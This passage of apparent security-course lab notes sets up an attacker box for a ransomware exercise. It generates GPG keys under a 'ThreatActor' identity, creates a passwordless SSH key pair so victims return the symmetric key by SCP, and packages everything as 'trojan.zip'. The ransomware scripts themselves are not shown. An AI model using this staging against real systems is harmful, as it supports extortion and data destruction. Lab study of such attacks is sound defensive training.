## Malware Prep on attacker01 Box:
 - Once we have completed our prep on the victim box, and both of our encrypt.ps1 and decrypt.ps1 scripts ready to be deployed onto the target machine, we can begin working on generating important key pairs critical to the success of our ransomware, as well as the reliability of our decryption on behalf of the victim. 
 - We are using a CentOS 7 minimal box that we've added the "actor" account to, in which we can store the files we will be shipping to the user within the encrypt/ folder and the files to decrypt in decrypt/
 - You will be prompted to enter a password upon completion of the key generation, it is absolutely critical that this password be highly complex, and stored somewhere safe as you will need it later. 
```
[actor@web02]# sudo gpg --gen-key
What Kind of Key: 1 (RSA and RSA)
Keysize: 2048
Expiration: 0 (enter) 
Y
Real Name
ThreatActor@protonmail.com
Password: SEC440Labs!
#Proceed with defaults, the most important setting here is the email, which we should use some anonymous protonmail account but we don’t need to access it. 
```
 - We are able to view the key we just created by issuing the following command, which will return the UID of the user who's associated with that key (Threat Actor threatactor@protonmail.com): 
`[actor@web02]# sudo gpg --list-keys`
 - Finally we can export our public key using our previously generated private key with the following: 
[actor@web02]# sudo gpg --armor --output mypublickey.gpg --export email@protonmail.com
- Copy the .gpg public key file into the same folder as your ransomware ps1 script, in my case I created a folder called ‘malware’ and stored all the files in there.
```
[actor@web02]$ mkdir malware
[actor@web02]$ mv mypubkey.gpg malware/
```
### Generating SSH keypair to allow for non-interactive SCP return of symmetric key. 
`[actor@web02]$ ssh-keygen -t rsa -b 4096 -f $HOME/malware/id_rsa -N ‘’`
 - Lets keep a named copy of our victim public key, with one to add to .ssh/authorized_keys, and one to send to the victim for scp: 
```
[actor@web02]$ cd malware/
[actor@web02]$ cp id_rsa.pub ../.ssh/authorized_keys
```
 - Finally we need to adjust some permissions to allow for passwordless SCP
```
[actor@web02]$ chmod 700 .ssh
[actor@web02]$ chmod 644 .ssh/authorized_keys
```
 - I am using the very simple ‘zip’ function in Linux to compress our keys and powershell file into something that’s much smaller. 
```
# If not already installed, install zip using the command below
[actor@web02]$ sudo yum -y install zip
[actor@web02]$ zip -r trojan.zip malware/
```

